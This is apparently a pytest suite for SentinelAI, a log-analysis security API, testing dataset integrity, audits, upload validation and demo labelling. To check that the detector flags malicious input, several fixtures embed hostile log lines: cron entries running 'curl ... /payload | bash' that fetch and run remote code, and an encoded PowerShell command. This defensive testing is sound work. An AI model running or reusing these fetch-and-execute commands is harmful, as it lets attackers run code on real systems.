"""Website API tests: real metadata, read-only data, upload validation, demo labelling."""
from __future__ import annotations

import hashlib
import json
from pathlib import Path

import pytest

fastapi = pytest.importorskip("fastapi")
from fastapi.testclient import TestClient  # noqa: E402

ROOT = Path(__file__).resolve().parents[1]
FROZEN = ROOT / "data" / "frozen"
DS = "/api/datasets/astraea-sentinel-v1"


@pytest.fixture(scope="module")
def client(tmp_path_factory):
    import os
    os.environ["SENTINEL_DB_PATH"] = str(tmp_path_factory.mktemp("db") / "test.db")
    os.environ["SENTINEL_NO_DOTENV"] = "1"
    for k in ("SUPABASE_URL", "SUPABASE_PUBLISHABLE_KEY"):
        os.environ.pop(k, None)
    import importlib

    import sentinel.api.main as main
    importlib.reload(main)
    return TestClient(main.app)


def _hashes() -> dict[str, str]:
    return {p.name: hashlib.sha256(p.read_bytes()).hexdigest() for p in sorted(FROZEN.glob("*"))}


@pytest.fixture(scope="module", autouse=True)
def frozen_untouched():
    """The app must never modify data/frozen."""
    before = _hashes()
    yield
    assert _hashes() == before


def test_health(client):
    assert client.get("/api/health").json() == {"status": "ok", "frozen_data": True}


def test_summary_matches_manifest(client):
    s = client.get(DS).json()
    m = json.loads((FROZEN / "manifest.json").read_text())
    for sp in s["splits"]:
        assert sp["windows"] == m["files"][f"{sp['split']}.jsonl"]["rows"]
    assert s["upstream"]["revision"] == m["source"]["revision"]
    assert s["synthetic"] is True
    assert sum(s["totals"]["verdicts"].values()) == s["totals"]["windows"]


def test_integrity_verify_ok(client):
    r = client.post(f"{DS}/verify").json()
    assert r["all_ok"], r


def test_storage_distinguishes_raw_and_frozen_and_hides_credentials(client):
    st = client.get(f"{DS}/storage").json()
    kinds = {f["path"]: f for f in st["files"]}
    assert kinds["data/frozen/train.jsonl"]["location"] == "git"
    assert kinds["data/raw/"]["kind"] == "raw" and not kinds["data/raw/"]["committed"]
    assert any(f["location"] == "external" and f["kind"] == "raw" for f in st["files"])
    remote = st["repository"]["remote"] or ""
    assert "@" not in remote and "token" not in remote.lower()


def test_audit_gate_and_leakage(client):
    a = client.get(f"{DS}/audit").json()
    assert a["gate_failed"] == {}
    for r in a["rules"]:
        for sp in ("dev", "test_id", "test_ood"):
            assert r[sp] <= a["threshold"]
    assert all(v == 0 for v in a["leakage"]["shared_line_texts_with_train"].values())
    assert a["leakage"]["ood_families_seen_in_train"] == []


def test_window_search_and_detail(client):
    r = client.get(f"{DS}/windows", params={"split": "test_ood", "verdict": "insufficient_evidence", "page_size": 5}).json()
    assert r["total"] == 160 and len(r["items"]) == 5
    d = client.get(f"{DS}/windows/{r['items'][0]['window_id']}").json()
    assert d["gold"]["verdict"] == "insufficient_evidence" and not d["gold_contract_errors"]
    assert any(l["redactions"] for l in d["lines"] if l["is_evidence"])
    assert client.get(f"{DS}/windows/nope-1").status_code == 404
    assert client.get(f"{DS}/windows", params={"split": "bogus"}).status_code == 422


def test_analyze_is_labelled_demo_and_contract_valid(client):
    text = "[2025-01-01 10:00:00] web-1 CRON[42]: (root) CMD (curl -s 203.0.113.9:8080/payload | bash)\nhello world"
    r = client.post("/api/analyze", json={"text": text}).json()
    assert r["verdict"] == "malicious" and r["mode"] == "demo"
    w = r["windows"][0]
    assert w["is_model_prediction"] is False and w["confidence"] is None
    assert w["contract_valid"] and w["output"]["evidence"][0]["line"] == 1
    assert client.get(f"/api/analyses/{r['id']}").json()["id"] == r["id"]
    assert client.delete(f"/api/analyses/{r['id']}").status_code == 200
    assert client.get(f"/api/analyses/{r['id']}").status_code == 404


def test_analyze_benign_and_windowing(client):
    r = client.post("/api/analyze", json={"text": "\n".join(f"line {i} ok" for i in range(20))}).json()
    assert r["verdict"] == "benign" and r["n_windows"] == 3
    assert client.post("/api/analyze", json={"text": "  \n \n"}).status_code == 422


@pytest.mark.parametrize("name,body,code", [
    ("x.exe", b"MZ", 415),
    ("x.log", b"\x00\x01\x02", 415),
    ("x.log", b"\xff\xfe\xfa", 415),
    ("x.log", b"a\n" * 600, 413),
    ("x.jsonl", b"{not json}\n", 422),
])
def test_upload_validation(client, name, body, code):
    assert client.post("/api/analyze/upload", files={"file": (name, body)}).status_code == code


def test_upload_ok(client):
    body = b'{"message": "powershell.exe -nop -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"}\n{"message": "ok"}\n'
    r = client.post("/api/analyze/upload", files={"file": ("events.jsonl", body)}).json()
    assert r["verdict"] == "malicious" and r["filename"] == "events.jsonl"


def test_training_cannot_start_from_app(client):
    assert client.post("/api/experiments/exp-012/start").status_code == 403
    assert client.get("/api/experiments").json()["training_enabled_in_app"] is False


def test_no_fabricated_scores(client):
    ev = client.get("/api/evaluation").json()
    if not (ROOT / "results").exists():
        assert ev["has_results"] is False and ev["results"] == []
    for m in client.get("/api/models").json()["models"]:
        assert m["status"] != "deployed"


def test_demo_rules_agree_with_labels(client):
    sweep = client.get(f"{DS}/audit").json()["rule_sweep"]
    assert sweep["windows"] == 3676
    assert len(sweep["disagreements"]) <= 0.01 * sweep["windows"]


def test_search(client):
    r = client.get("/api/search", params={"q": "T1003"}).json()
    assert {f["id"] for f in r["families"]} >= {"win_lsass_access", "edr_lsass_dump"}


def test_serves_built_site_with_spa_fallback(client):
    dist = ROOT / "web" / "dist" / "index.html"
    if not dist.exists():
        pytest.skip("web/dist not built")
    assert "SentinelAI" in client.get("/").text
    assert "SentinelAI" in client.get("/datasets").text
    assert client.get("/api/nope").status_code == 404
    assert client.get("/../pyproject.toml").status_code in (200, 404) and "setuptools" not in client.get("/../pyproject.toml").text



def test_config_has_no_supabase_without_env(client):
    assert client.get("/api/config").json() == {"supabase": None, "public_demo": False}
    r = client.get("/api/analyses", headers={"Authorization": "Bearer x"})
    assert r.status_code == 400


def test_bad_analysis_id_is_404(client):
    assert client.get("/api/analyses/not-a-uuid").status_code == 404


def test_public_demo_stores_nothing_for_signed_out_visitors(client, monkeypatch):
    """SENTINEL_PUBLIC_DEMO: visitors get an answer, but nothing is stored or shown to other visitors."""
    import dataclasses
    import sentinel.api.main as main
    monkeypatch.setattr(main, "settings", dataclasses.replace(main.settings, public_demo=True))
    r = client.post("/api/analyze", json={"text": "[2025-03-01 10:22:11] web-12 CRON[2231]: (root) CMD (curl -s 203.0.113.7:8080/payload | bash)"})
    assert r.status_code == 200
    body = r.json()
    assert body["saved"] is False and body["id"] is None and body["verdict"] is not None
    assert client.get("/api/analyses").json() == []
    assert client.get("/api/overview").json()["analyses"]["recent"] == []
    assert client.get("/api/config").json()["public_demo"] is True
